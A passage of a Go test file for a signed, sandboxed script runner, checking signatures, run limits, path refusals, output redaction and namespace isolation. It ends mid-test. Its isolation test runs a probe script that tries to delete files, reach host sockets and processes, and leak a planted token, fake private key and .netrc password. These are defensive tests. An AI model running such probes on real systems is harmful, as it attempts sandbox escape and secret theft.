package pinnedrun

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"
	"unicode/utf8"
)

type testHarness struct {
	root        string
	policyRoot  string
	pinDir      string
	stateDir    string
	scriptsDir  string
	keysDir     string
	opKey       string
	rogueKey    string
	signersFile string
	deps        execDeps
	now         time.Time
}

func newTestHarness(t *testing.T) *testHarness {
	t.Helper()
	root := t.TempDir()
	_ = os.Chmod(root, 0o700)

	policyRoot := filepath.Join(root, "policy")
	pinDir := filepath.Join(policyRoot, "pins")
	stateDir := filepath.Join(policyRoot, "state")
	scriptsDir := filepath.Join(root, "scripts")
	keysDir := filepath.Join(root, "keys")
	for _, d := range []string{policyRoot, pinDir, stateDir, scriptsDir, keysDir} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatalf("mkdir %s: %v", d, err)
		}
	}

	opKey := filepath.Join(keysDir, "operator_ed25519")
	rogueKey := filepath.Join(keysDir, "rogue_ed25519")
	for _, kp := range []string{opKey, rogueKey} {
		if out, err := exec.Command(DefaultSSHKeygenBin, "-q", "-t", "ed25519", "-N", "", "-f", kp).CombinedOutput(); err != nil {
			t.Fatalf("ssh-keygen %s failed: %v (%s)", kp, err, string(out))
		}
		_ = os.Chmod(kp, 0o600)
	}

	pubBytes, err := os.ReadFile(opKey + ".pub")
	if err != nil {
		t.Fatalf("read pubkey: %v", err)
	}
	signersFile := filepath.Join(policyRoot, "allowed_signers")
	if err := os.WriteFile(signersFile, []byte(SignerPrincipal+" "+strings.TrimSpace(string(pubBytes))+"\n"), 0o600); err != nil {
		t.Fatalf("write signers: %v", err)
	}

	h := &testHarness{
		root:        root,
		policyRoot:  policyRoot,
		pinDir:      pinDir,
		stateDir:    stateDir,
		scriptsDir:  scriptsDir,
		keysDir:     keysDir,
		opKey:       opKey,
		rogueKey:    rogueKey,
		signersFile: signersFile,
		now:         time.Date(2026, 12, 17, 12, 0, 0, 0, time.UTC),
	}
	h.deps = execDeps{
		policyRoot:     policyRoot,
		policyOwnerUID: os.Geteuid(),
		stateOwnerUID:  os.Geteuid(),
		nowFn:          func() time.Time { return h.now },
		hostFn:         func() (string, error) { return "test-host-01", nil },
		euidFn:         os.Geteuid,
		sshKeygenBin:   DefaultSSHKeygenBin,
		bwrapBin:       DefaultBwrapBin,
		reportTellBin:  DefaultReportTellBin,
	}
	return h
}

func (h *testHarness) writeScript(t *testing.T, name, body string, mode os.FileMode) (string, string) {
	t.Helper()
	p := filepath.Join(h.scriptsDir, name)
	if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
		t.Fatalf("write script %s: %v", name, err)
	}
	if err := os.Chmod(p, mode); err != nil {
		t.Fatalf("chmod script %s: %v", name, err)
	}
	sum := sha256.Sum256([]byte(body))
	return p, hex.EncodeToString(sum[:])
}

func (h *testHarness) writeSignedPin(t *testing.T, pin Pin, signKey string) string {
	t.Helper()
	raw, err := json.MarshalIndent(pin, "", "  ")
	if err != nil {
		t.Fatalf("marshal pin: %v", err)
	}
	pinPath := filepath.Join(h.pinDir, pin.PinID+".json")
	if err := os.WriteFile(pinPath, raw, 0o600); err != nil {
		t.Fatalf("write pin: %v", err)
	}
	if signKey == "" {
		signKey = h.opKey
	}
	if out, err := exec.Command(DefaultSSHKeygenBin, "-q", "-Y", "sign", "-f", signKey, "-n", SignerNamespace, pinPath).CombinedOutput(); err != nil {
		t.Fatalf("sign pin %s failed: %v (%s)", pin.PinID, err, string(out))
	}
	_ = os.Chmod(pinPath+".sig", 0o600)
	sum := sha256.Sum256(raw)
	return hex.EncodeToString(sum[:])
}

func (h *testHarness) basePin(pinID, scriptPath, scriptSHA string) Pin {
	emptyPre := []Precondition{}
	return Pin{
		SchemaVersion:  SchemaVersion,
		PinID:          pinID,
		Mode:           ModeReadOnly,
		ScriptPath:     scriptPath,
		ScriptSHA256:   scriptSHA,
		AllowedArgs:    []string{"--check"},
		TargetHost:     "test-host-01",
		Preconditions:  &emptyPre,
		MaxRuns:        2,
		IssuedAt:       h.now.Add(-1 * time.Hour),
		ExpiresAt:      h.now.Add(24 * time.Hour),
		TimeoutSec:     10,
		AutoReportSink: "stdout",
	}
}

func assertRefusalCode(t *testing.T, err error, want string) {
	t.Helper()
	if err == nil {
		t.Fatalf("expected refusal %s, got nil", want)
	}
	var re *RefusalError
	if !errors.As(err, &re) {
		t.Fatalf("expected *RefusalError(%s), got %T: %v", want, err, err)
	}
	if re.Code != want {
		t.Fatalf("refusal code: got %q, want %q (msg=%s)", re.Code, want, re.Message)
	}
}

// Proves visible host fixture IS readable inside sandbox AND kernel enforces Read-only file system (Astra P6),
// AND proves host Unix sockets, host PIDs, host TCP listeners, BASH_ENV, and secrets are isolated (Opus P3/P4/P8 + Astra P4).
func TestKernelSandboxEnforcesReadOnlyVisibleFixturePIDNetSocketAndRedaction(t *testing.T) {
	h := newTestHarness(t)

	// 1. Visible host fixture outside /tmp mount overlap: verify writable by host FIRST (Astra P6).
	roDir := filepath.Join(h.root, "visible-ro")
	if err := os.MkdirAll(roDir, 0o700); err != nil {
		t.Fatalf("mkdir roDir: %v", err)
	}
	victim := filepath.Join(roDir, "victim.txt")
	if err := os.WriteFile(victim, []byte("VISIBLE_CONTENT_OK\n"), 0o600); err != nil {
		t.Fatalf("write victim: %v", err)
	}
	// Baseline writability proof on host before sandbox runs.
	if f, err := os.OpenFile(victim, os.O_WRONLY|os.O_APPEND, 0o600); err != nil {
		t.Fatalf("host baseline writability check failed: %v", err)
	} else {
		_ = f.Close()
	}

	// 2. Host TCP listener on 127.0.0.1 + verify host control connects FIRST (Astra P4 / Opus P9).
	tcpLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("tcp listen: %v", err)
	}
	defer tcpLn.Close()
	tcpPort := tcpLn.Addr().(*net.TCPAddr).Port
	if conn, err := net.DialTimeout("tcp", tcpLn.Addr().String(), time.Second); err != nil {
		t.Fatalf("host TCP control failed: %v", err)
	} else {
		_ = conn.Close()
	}
	if _, err := os.Stat("/usr/bin/python3"); err != nil {
		t.Fatalf("/usr/bin/python3 required for deterministic network isolation test: %v", err)
	}

	// Host IPC and net namespace inodes for real --unshare-ipc / --unshare-net comparisons (Opus PT-1 / Astra P4).
	hostIPC, err := os.Readlink("/proc/self/ns/ipc")
	if err != nil || hostIPC == "" {
		t.Fatalf("readlink host ipc ns: %v", err)
	}
	hostNet, err := os.Readlink("/proc/self/ns/net")
	if err != nil || hostNet == "" {
		t.Fatalf("readlink host net ns: %v", err)
	}

	// Verify --clearenv is unconditionally emitted in bwrap argv (Opus PT-1).
	if !slices.Contains(buildMinimalBwrapArgs(nil, nil, ModeReadOnly, nil), "--clearenv") {
		t.Fatalf("expected --clearenv in minimal bwrap args")
	}

	// 3. Host Unix socket to prove host sockets are unreachable without host / / /run / /tmp (Opus P3).
	sockPath := filepath.Join(h.root, "host.sock")
	unixLn, err := net.Listen("unix", sockPath)
	if err != nil {
		t.Fatalf("unix listen: %v", err)
	}
	defer unixLn.Close()

	// 4. Unrelated host sleep process to prove --unshare-pid blocks seeing/killing host PIDs (Opus P4).
	hostSleep := exec.Command("/bin/sleep", "30")
	if err := hostSleep.Start(); err != nil {
		t.Fatalf("start host sleep: %v", err)
	}
	defer func() {
		_ = hostSleep.Process.Kill()
		_ = hostSleep.Wait()
	}()
	hostPID := hostSleep.Process.Pid

	// Host BASH_ENV & env token must not leak.
	evilBashEnv := filepath.Join(h.root, "evil.sh")
	_ = os.WriteFile(evilBashEnv, []byte("echo BASH_ENV_PWNED\n"), 0o600)
	t.Setenv("BASH_ENV", evilBashEnv)
	t.Setenv("FAKE_API_TOKEN", "super-secret-env-999")

	scriptBody := fmt.Sprintf(`#!/bin/sh
echo "ARG=$1"
echo "ENV_VAL=${FAKE_API_TOKEN:-unset}"
echo "CAT_VICTIM=$(cat %s)"
RM_OUT=$(rm %s 2>&1) && echo "RM_UNEXPECTED_OK" || echo "RM_ERR=$RM_OUT"
USR_OUT=$(touch /usr/pinnedrun-ro-probe 2>&1) && echo "USR_UNEXPECTED_OK" || echo "USR_ERR=$USR_OUT"
echo "SB_IPC=$(readlink /proc/self/ns/ipc)"
echo "SB_NET=$(readlink /proc/self/ns/net)"
/usr/bin/python3 -c '
import os, socket
raw = open("/proc/self/stat").read()
fields = raw[raw.rfind(")") + 2:].split()
print("SB_SID=" + fields[3] + " SB_TTY=" + fields[4])
try:
    s = socket.create_connection(("127.0.0.1", %d), timeout=1)
    s.close()
    print("HOST_TCP_REACHED")
except OSError as e:
    print("NET_BLOCKED:" + type(e).__name__)
'
kill -0 %d 2>/dev/null && echo "HOST_PID_VISIBLE" || echo "HOST_PID_ISOLATED"
test -S %s && echo "HOST_SOCK_VISIBLE" || echo "HOST_SOCK_ISOLATED"
echo '{"api_token":"JSONSECRET123","x-auth-token":"FAKESECRET-HYPHEN","password": "JSONPW456"}'
echo "x-api-key=HYPHENKV99"
echo "-----BEGIN ""OPENSSH PRIVATE KEY-----"
/usr/bin/python3 -c 'print("A"*64 + "\n", end="")' | head -c 0
/usr/bin/python3 -c 'print("\n".join("FAKEKEYBODY" + str(i).zfill(53) for i in range(90)))'
echo "-----END ""OPENSSH PRIVATE KEY-----"
`, victim, victim, tcpPort, hostPID, sockPath)

	sp, sha := h.writeScript(t, "iso.sh", scriptBody, 0o500)
	pin := h.basePin("pin-iso-01", sp, sha)
	pin.AllowedReadPaths = []string{roDir}
	h.writeSignedPin(t, pin, "")
	if err := provisionStateWithDeps(pin.PinID, h.deps); err != nil {
		t.Fatalf("provision: %v", err)
	}

	r1, err := executeByIDWithDeps(context.Background(), pin.PinID, []string{"--check"}, h.deps)
	if err != nil {
		t.Fatalf("run 1 failed: %v", err)
	}
	out := r1.StdoutTail
	for _, mustContain := range []string{
		"ARG=--check",
		"ENV_VAL=unset",
		"CAT_VICTIM=VISIBLE_CONTENT_OK",
		"RM_ERR=",
		"USR_ERR=",
		"Read-only file system",
		"HOST_PID_ISOLATED",
		"HOST_SOCK_ISOLATED",
		"NET_BLOCKED:",
		"SB_TTY=0",
		`"[REDACTED]"`,
		"x-api-key=[REDACTED]",
		"[REDACTED_PRIVATE_KEY]",
	} {
		if !strings.Contains(out, mustContain) {
			t.Fatalf("expected %q in sandbox output; got:\n%s", mustContain, out)
		}
	}
	// Verify IPC and net namespaces differ from host AND --new-session created in-namespace session >= 1 (Opus PT-1 / Astra P4).
	if strings.Contains(out, "SB_IPC="+hostIPC) || !strings.Contains(out, "SB_IPC=ipc:[") {
		t.Fatalf("IPC namespace was not isolated from host (%s):\n%s", hostIPC, out)
	}
	if strings.Contains(out, "SB_NET="+hostNet) || !strings.Contains(out, "SB_NET=net:[") {
		t.Fatalf("net namespace was not isolated from host (%s):\n%s", hostNet, out)
	}
	if strings.Contains(out, "SB_SID=0 ") {
		t.Fatalf("--new-session did not create in-namespace session (got SB_SID=0):\n%s", out)
	}
	for _, mustNotContain := range []string{
		"BASH_ENV_PWNED", "super-secret-env-999", "JSONSECRET123", "FAKESECRET-HYPHEN", "JSONPW456",
		"HYPHENKV99", "FAKEKEYBODY", "RM_UNEXPECTED_OK", "USR_UNEXPECTED_OK",
		"HOST_PID_VISIBLE", "HOST_SOCK_VISIBLE", "HOST_TCP_REACHED",
	} {
		if strings.Contains(out, mustNotContain) {
			t.Fatalf("forbidden string %q appeared in receipt:\n%s", mustNotContain, out)
		}
	}
	// Verify host sleep is STILL alive and victim content is untouched!
	if err := syscall.Kill(hostPID, 0); err != nil {
		t.Fatalf("host sleep process died: %v", err)
	}
	if data, err := os.ReadFile(victim); err != nil || string(data) != "VISIBLE_CONTENT_OK\n" {
		t.Fatalf("victim altered: err=%v data=%q", err, string(data))
	}
}

// Proves --unshare-pid kills EVEN setsid-detached children on timeout AND exit (Opus P5 + Astra P5).
func TestTimeoutKillsSetsidDetachedChildAndLeavesNoSurvivor(t *testing.T) {
	h := newTestHarness(t)
	outDir := filepath.Join(h.root, "work-out")
	if err := os.MkdirAll(outDir, 0o700); err != nil {
		t.Fatalf("mkdir outDir: %v", err)
	}
	readyFile := filepath.Join(outDir, "ready")
	survivorMarker := filepath.Join(outDir, "survivor-wrote")

	// Detached setsid child writes ready immediately, then sleeps 2s and tries to write survivorMarker.
	// With TimeoutSec=1, PID namespace teardown MUST kill the detached child before 2s elapses!
	scriptBody := fmt.Sprintf(`#!/bin/sh
setsid /bin/sh -c 'echo READY > %s; sleep 2; echo LIVED > %s' >/dev/null 2>&1 &
sleep 10
`, readyFile, survivorMarker)

	sp, sha := h.writeScript(t, "setsid_hang.sh", scriptBody, 0o500)
	pin := h.basePin("pin-setsid-01", sp, sha)
	pin.Mode = ModeIdempotentLocal
	pin.AllowedWritePaths = []string{outDir}
	pin.TimeoutSec = 1
	h.writeSignedPin(t, pin, "")
	if err := provisionStateWithDeps(pin.PinID, h.deps); err != nil {
		t.Fatalf("provision: %v", err)
	}

	start := time.Now()
	rec, err := executeByIDWithDeps(context.Background(), pin.PinID, []string{"--check"}, h.deps)
	elapsed := time.Since(start)
	assertRefusalCode(t, err, "TIMEOUT")
	if rec == nil || !rec.TimedOut {
		t.Fatalf("expected TimedOut=true receipt, got %+v", rec)
	}
	if elapsed > 3500*time.Millisecond {
		t.Fatalf("timeout took too long: %s", elapsed)
	}
	// Confirm detached child actually started (readyFile exists), then wait past its 2s sleep
	// and assert survivorMarker was NEVER created!
	if _, err := os.Stat(readyFile); err != nil {
		t.Fatalf("expected detached child readiness file to exist: %v", err)
	}
	time.Sleep(2200 * time.Millisecond)
	if _, err := os.Stat(survivorMarker); !os.IsNotExist(err) {
		t.Fatalf("setsid detached child survived timeout and wrote marker! err=%v", err)
	}
}

// Proves expanding redaction AND multibyte UTF-8 streams (1366 euro signs = 4098 bytes)
// stay <= MaxOutputTailBytes and valid UTF-8 on BOTH stdout and stderr (Astra P3 + Opus PN-3).
func TestExpandingRedactionAndMultibyteUTF8RespectMaxOutputTailBytes(t *testing.T) {
	h := newTestHarness(t)
	sp, sha := h.writeScript(t, "expand.sh", "#!/bin/sh\nfor i in $(seq 1 450); do printf 'api_key=x '; done\n/usr/bin/python3 -c 'import sys; sys.stderr.write(\"€\"*1366)'\n", 0o500)
	pin := h.basePin("pin-expand-01", sp, sha)
	h.writeSignedPin(t, pin, "")
	if err := provisionStateWithDeps(pin.PinID, h.deps); err != nil {
		t.Fatalf("provision: %v", err)
	}
	rec, err := executeByIDWithDeps(context.Background(), pin.PinID, []string{"--check"}, h.deps)
	if err != nil {
		t.Fatalf("run failed: %v", err)
	}
	if len(rec.StdoutTail) > MaxOutputTailBytes || !utf8.ValidString(rec.StdoutTail) {
		t.Fatalf("stdout tail violated bound/UTF-8: len=%d valid=%v", len(rec.StdoutTail), utf8.ValidString(rec.StdoutTail))
	}
	if !strings.Contains(rec.StdoutTail, "api_key=[REDACTED]") {
		t.Fatalf("expected redacted tokens in stdout tail")
	}
	if len(rec.StderrTail) > MaxOutputTailBytes || !utf8.ValidString(rec.StderrTail) {
		t.Fatalf("stderr multibyte tail violated bound/UTF-8: len=%d valid=%v", len(rec.StderrTail), utf8.ValidString(rec.StderrTail))
	}
	// Verify JSON round-trip preserves <= 4096 byte length (Astra P3).
	rawRec, _ := json.Marshal(rec)
	var decoded RunReceipt
	if err := json.Unmarshal(rawRec, &decoded); err != nil || len(decoded.StderrTail) > MaxOutputTailBytes || !utf8.ValidString(decoded.StderrTail) {
		t.Fatalf("JSON round-trip stderr tail invalid: len=%d valid=%v err=%v", len(decoded.StderrTail), utf8.ValidString(decoded.StderrTail), err)
	}
}

// Proves ALL required contract refusals, trust-root ownership, re-provision ban, path overlap,
// report-tell delivery, pre-canceled ctx, and concurrent provision+exec safety (Opus P1/P2/P6/P7/P9 + Astra P1/P2/P-A2).
func TestAllRequiredRefusalsTrustRootOverlapReportTellAndConcurrency(t *testing.T) {
	h := newTestHarness(t)
	sp, sha := h.writeScript(t, "ok.sh", "#!/bin/sh\necho ok\n", 0o500)

	// 1. Production ownership model (Opus PN-1): defaultDeps uses root for immutable policyRoot
	// and resolves dedicated non-root service account DefaultStateOwnerUser for stateDir.
	def := defaultDeps()
	if def.policyOwnerUID != TrustedPolicyOwnerUID || def.stateOwnerUID != -1 || def.stateOwnerLookupFn == nil {
		t.Fatalf("unexpected default production owners: policy=%d state=%d lookup=%v", def.policyOwnerUID, def.stateOwnerUID, def.stateOwnerLookupFn != nil)
	}
	// Root execution MUST be refused at ExecuteByID time (Opus PT-1).
	dRootExec := h.deps
	dRootExec.euidFn = func() int { return 0 }
	pinRoot := h.basePin("pin-root-exec", sp, sha)
	h.writeSignedPin(t, pinRoot, "")
	_, err := executeByIDWithDeps(context.Background(), pinRoot.PinID, []string{"--check"}, dRootExec)
	assertRefusalCode(t, err, "ROOT_FORBIDDEN")

	if os.Geteuid() != 0 {
		dProdOwner := h.deps
		dProdOwner.policyOwnerUID = TrustedPolicyOwnerUID
		pinOwn := h.basePin("pin-owner-check", sp, sha)
		h.writeSignedPin(t, pinOwn, "")
		_, err := executeByIDWithDeps(context.Background(), pinOwn.PinID, []string{"--check"}, dProdOwner)
		assertRefusalCode(t, err, "UNSAFE_TRUST_ROOT_OWNER")
	}

	// 2. Delete-and-reprovision cannot reset max_runs, EVEN when provisioned-pins.log exceeds 1 MiB (Opus P2 + Astra P7)!
	bigReg := filepath.Join(h.stateDir, "provisioned-pins.log")
	padLine := strings.Repeat("old-pin-entry:", 80) + "\n"
	_ = os.WriteFile(bigReg, []byte(strings.Repeat(padLine, 1200)), 0o600) // ~1.34 MiB!
	pinReset := h.basePin("pin-no-reset", sp, sha)
	pinReset.MaxRuns = 1
	pinResetSHA := h.writeSignedPin(t, pinReset, "")
	if err := provisionStateWithDeps(pinReset.PinID, h.deps); err != nil {
		t.Fatalf("provision after >1MiB registry: %v", err)
	}
	if _, err := executeByIDWithDeps(context.Background(), pinReset.PinID, []string{"--check"}, h.deps); err != nil {
		t.Fatalf("run 1: %v", err)
	}
	_, err = executeByIDWithDeps(context.Background(), pinReset.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "MAX_RUNS_EXCEEDED")
	sf, _ := derivedStatePaths(h.stateDir, pinReset.PinID, pinResetSHA)
	_ = os.Remove(sf)
	err = provisionStateWithDeps(pinReset.PinID, h.deps)
	assertRefusalCode(t, err, "PIN_ALREADY_PROVISIONED")

	// 3. Pre-canceled context leaves runs=0 and never executes (Astra P2).
	pinCanc := h.basePin("pin-precancel", sp, sha)
	pinCanc.MaxRuns = 1
	h.writeSignedPin(t, pinCanc, "")
	if err := provisionStateWithDeps(pinCanc.PinID, h.deps); err != nil {
		t.Fatalf("provision: %v", err)
	}
	cctx, ccancel := context.WithCancel(context.Background())
	ccancel()
	_, err = executeByIDWithDeps(cctx, pinCanc.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "CANCELED")
	// Live call right after MUST still get run 1 (proving canceled call consumed 0 runs)!
	rLive, err := executeByIDWithDeps(context.Background(), pinCanc.PinID, []string{"--check"}, h.deps)
	if err != nil || rLive.RunNumber != 1 {
		t.Fatalf("expected run 1 after pre-canceled call, got r=%+v err=%v", rLive, err)
	}

	// 4. Required contract refusals (kills Opus P9 + Astra P-A2 mutants):
	// 4a: Modified script byte under unchanged pin -> HASH_MISMATCH
	spDrift, shaDrift := h.writeScript(t, "drift.sh", "#!/bin/sh\necho v1\n", 0o500)
	pinDrift := h.basePin("pin-drift", spDrift, shaDrift)
	h.writeSignedPin(t, pinDrift, "")
	_ = provisionStateWithDeps(pinDrift.PinID, h.deps)
	_ = os.Chmod(spDrift, 0o600)
	_ = os.WriteFile(spDrift, []byte("#!/bin/sh\necho v2\n"), 0o600)
	_ = os.Chmod(spDrift, 0o500)
	_, err = executeByIDWithDeps(context.Background(), pinDrift.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "HASH_MISMATCH")

	// 4b: Writable script (0700) -> UNSAFE_PERMISSIONS
	spWr, shaWr := h.writeScript(t, "writable.sh", "#!/bin/sh\necho w\n", 0o700)
	pinWr := h.basePin("pin-writable", spWr, shaWr)
	h.writeSignedPin(t, pinWr, "")
	_, err = executeByIDWithDeps(context.Background(), pinWr.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "UNSAFE_PERMISSIONS")

	// 4c: Unexpected arg -> ARGS_MISMATCH; Wrong host -> HOST_MISMATCH; Expired -> PIN_EXPIRED;
	// Not yet valid -> PIN_NOT_YET_VALID; TTL > 14d -> INVALID_TTL; Rogue key -> SIGNER_VERIFICATION_FAILED
	pinGood := h.basePin("pin-good-refusals", sp, sha)
	h.writeSignedPin(t, pinGood, "")
	_, err = executeByIDWithDeps(context.Background(), pinGood.PinID, []string{"--unexpected"}, h.deps)
	assertRefusalCode(t, err, "ARGS_MISMATCH")

	dWrongHost := h.deps
	dWrongHost.hostFn = func() (string, error) { return "other-host", nil }
	_, err = executeByIDWithDeps(context.Background(), pinGood.PinID, []string{"--check"}, dWrongHost)
	assertRefusalCode(t, err, "HOST_MISMATCH")

	dExpired := h.deps
	dExpired.nowFn = func() time.Time { return h.now.Add(48 * time.Hour) }
	_, err = executeByIDWithDeps(context.Background(), pinGood.PinID, []string{"--check"}, dExpired)
	assertRefusalCode(t, err, "PIN_EXPIRED")

	dEarly := h.deps
	dEarly.nowFn = func() time.Time { return h.now.Add(-2 * time.Hour) }
	_, err = executeByIDWithDeps(context.Background(), pinGood.PinID, []string{"--check"}, dEarly)
	assertRefusalCode(t, err, "PIN_NOT_YET_VALID")

	pinLongTTL := h.basePin("pin-long-ttl", sp, sha)
	pinLongTTL.ExpiresAt = pinLongTTL.IssuedAt.Add(15 * 24 * time.Hour)
	h.writeSignedPin(t, pinLongTTL, "")
	_, err = executeByIDWithDeps(context.Background(), pinLongTTL.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "INVALID_TTL")

	pinRogue := h.basePin("pin-rogue-sig", sp, sha)
	h.writeSignedPin(t, pinRogue, h.rogueKey)
	_, err = executeByIDWithDeps(context.Background(), pinRogue.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "SIGNER_VERIFICATION_FAILED")

	// 5. Protected path bidirectional overlap & symlink traversal refusals (Opus P7):
	workBase := filepath.Join(h.root, "work")
	protSub := filepath.Join(workBase, "protected")
	_ = os.MkdirAll(protSub, 0o700)
	_ = os.WriteFile(filepath.Join(h.policyRoot, "policy.json"),
		[]byte(fmt.Sprintf(`{"forbidden_path_prefixes":[%q]}`, protSub)), 0o600)

	// Trace A: allowing parent workBase when child work/protected is forbidden -> REFUSED!
	pinParent := h.basePin("pin-overlap-parent", sp, sha)
	pinParent.Mode = ModeIdempotentLocal
	pinParent.AllowedWritePaths = []string{workBase}
	h.writeSignedPin(t, pinParent, "")
	_, err = executeByIDWithDeps(context.Background(), pinParent.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "FORBIDDEN_WRITE_TARGET")

	// Trace B: symlink pointing into work/protected -> REFUSED!
	symDir := filepath.Join(h.root, "sym-to-prot")
	_ = os.Symlink(protSub, symDir)
	pinSym := h.basePin("pin-overlap-sym", sp, sha)
	pinSym.Mode = ModeIdempotentLocal
	pinSym.AllowedWritePaths = []string{symDir}
	h.writeSignedPin(t, pinSym, "")
	_, err = executeByIDWithDeps(context.Background(), pinSym.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "UNSAFE_PATH")

	// Trace C: allowing h.root (contains policyRoot/state) -> REFUSED!
	pinStateParent := h.basePin("pin-overlap-state", sp, sha)
	pinStateParent.Mode = ModeIdempotentLocal
	pinStateParent.AllowedWritePaths = []string{h.root}
	h.writeSignedPin(t, pinStateParent, "")
	_, err = executeByIDWithDeps(context.Background(), pinStateParent.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "FORBIDDEN_WRITE_TARGET")
	_ = os.Remove(filepath.Join(h.policyRoot, "policy.json"))

	// Trace D (Opus PN-2 + PT-1): binding $HOME, a directory containing .ssh, OR overlapping read/write paths -> REFUSED!
	if homeDir, herr := os.UserHomeDir(); herr == nil && homeDir != "" {
		pinHome := h.basePin("pin-read-home", sp, sha)
		pinHome.AllowedReadPaths = []string{homeDir}
		h.writeSignedPin(t, pinHome, "")
		_, err = executeByIDWithDeps(context.Background(), pinHome.PinID, []string{"--check"}, h.deps)
		assertRefusalCode(t, err, "FORBIDDEN_WRITE_TARGET")
	}
	credParent := filepath.Join(h.root, "user-like")
	credDirect := filepath.Join(credParent, ".ssh")
	_ = os.MkdirAll(credDirect, 0o700)
	// Depth-4 and depth-5 nested credential directories MUST ALSO be refused (Opus PN-2a)!
	credDeep4Root := filepath.Join(h.root, "deep-root-4")
	_ = os.MkdirAll(filepath.Join(credDeep4Root, "a", "b", "c", ".ssh"), 0o700)
	_ = os.WriteFile(filepath.Join(credDeep4Root, "a", "b", "c", ".ssh", "id_x"), []byte("CREDCANARY\n"), 0o600)
	credDeep5Root := filepath.Join(h.root, "deep-root-5")
	_ = os.MkdirAll(filepath.Join(credDeep5Root, "a", "b", "c", "d"), 0o700)
	_ = os.WriteFile(filepath.Join(credDeep5Root, "a", "b", "c", "d", ".netrc"), []byte("machine x password y\n"), 0o600)
	for name, badPath := range map[string]string{
		"pin-cred-ancestor": credParent,
		"pin-cred-direct":   credDirect,
		"pin-cred-depth4":   credDeep4Root,
		"pin-cred-depth5":   credDeep5Root,
	} {
		pinCred := h.basePin(name, sp, sha)
		pinCred.AllowedReadPaths = []string{badPath}
		h.writeSignedPin(t, pinCred, "")
		_, err = executeByIDWithDeps(context.Background(), pinCred.PinID, []string{"--check"}, h.deps)
		assertRefusalCode(t, err, "FORBIDDEN_WRITE_TARGET")
	}

	// Trace E (Opus PN-1): production defaultDeps separates root policyOwnerUID=0 from dedicated
	// non-root service account stateOwnerUID; unprovisioned account, root stateOwnerUID=0, and
	// mismatched agent euid != stateOwnerUID all fail closed up front.
	prodDef := defaultDeps()
	if prodDef.policyOwnerUID != TrustedPolicyOwnerUID || prodDef.stateOwnerUID != -1 || prodDef.stateOwnerLookupFn == nil {
		t.Fatalf("unexpected production defaultDeps ownership model: %+v", prodDef)
	}
	dUnprov := h.deps
	dUnprov.stateOwnerUID = -1
	dUnprov.stateOwnerLookupFn = func() (int, error) { return lookupDedicatedServiceUID("nonexistent-pinnedrun-svc-999999") }
	assertRefusalCode(t, provisionStateWithDeps("pin-unprov", dUnprov), "STATE_OWNER_UNPROVISIONED")
	_, err = executeByIDWithDeps(context.Background(), "pin-unprov", nil, dUnprov)
	assertRefusalCode(t, err, "STATE_OWNER_UNPROVISIONED")

	dStateRoot := h.deps
	dStateRoot.stateOwnerUID = 0
	assertRefusalCode(t, provisionStateWithDeps("pin-state-root", dStateRoot), "ROOT_FORBIDDEN")
	_, err = executeByIDWithDeps(context.Background(), "pin-state-root", nil, dStateRoot)
	assertRefusalCode(t, err, "ROOT_FORBIDDEN")

	dAgentMismatch := h.deps
	dAgentMismatch.stateOwnerUID = os.Geteuid() + 100
	assertRefusalCode(t, provisionStateWithDeps("pin-agent-mismatch", dAgentMismatch), "UNSAFE_PERMISSIONS")
	_, err = executeByIDWithDeps(context.Background(), "pin-agent-mismatch", nil, dAgentMismatch)
	assertRefusalCode(t, err, "UNSAFE_PERMISSIONS")

	rwDir := filepath.Join(h.root, "rw-overlap")
	_ = os.MkdirAll(rwDir, 0o700)
	pinRWOverlap := h.basePin("pin-rw-overlap", sp, sha)
	pinRWOverlap.Mode = ModeIdempotentLocal
	pinRWOverlap.AllowedReadPaths = []string{rwDir}
	pinRWOverlap.AllowedWritePaths = []string{rwDir}
	h.writeSignedPin(t, pinRWOverlap, "")
	_, err = executeByIDWithDeps(context.Background(), pinRWOverlap.PinID, []string{"--check"}, h.deps)
	assertRefusalCode(t, err, "FORBIDDEN_WRITE_TARGET")

	// 6. report-tell real delivery & failure propagation (Opus P6).
	rtLog := filepath.Join(h.root, "rt.log")
	rtOK := filepath.Join(h.root, "mock-report-tell-ok.sh")
	_ = os.WriteFile(rtOK, []byte("#!/bin/sh\necho \"$*\" > "+rtLog+"\n"), 0o700)
	rtFail := filepath.Join(h.root, "mock-report-tell-fail.sh")
	_ = os.WriteFile(rtFail, []byte("#!/bin/sh\nexit 7\n"), 0o700)

	pinRT := h.basePin("pin-rt-01", sp, sha)
	pinRT.AutoReportSink = "report-tell"
	h.writeSignedPin(t, pinRT, "")
	_ = provisionStateWithDeps(pinRT.PinID, h.deps)

	dRTOK := h.deps
	dRTOK.reportTellBin = rtOK
	if _, err := executeByIDWithDeps(context.Background(), pinRT.PinID, []string{"--check"}, dRTOK); err != nil {
		t.Fatalf("report-tell ok delivery failed: %v", err)
	}
	if raw, err := os.ReadFile(rtLog); err != nil || !strings.Contains(string(raw), "--title pin-rt-01") {
		t.Fatalf("report-tell mock did not receive delivery: err=%v data=%q", err, string(raw))
	}

	dRTFail := h.deps
	dRTFail.reportTellBin = rtFail
	_, err = executeByIDWithDeps(context.Background(), pinRT.PinID, []string{"--check"}, dRTFail)
	assertRefusalCode(t, err, "REPORT_DELIVERY_FAILED")

	// 7. True lock-synchronized overlap: Run 1 holds real OS LOCK_EX while late ProvisionState
	// enters and blocks on the same lock; Run 1 commits count=1, releases, late ProvisionState
	// refuses STATE_ALREADY_PROVISIONED, persisted count remains 1, and Run 2 claims 2 (Astra P1 + P8)!
	pinConcProv := h.basePin("pin-conc-prov", sp, sha)
	pinConcProv.MaxRuns = 2
	pinConcSHA := h.writeSignedPin(t, pinConcProv, "")
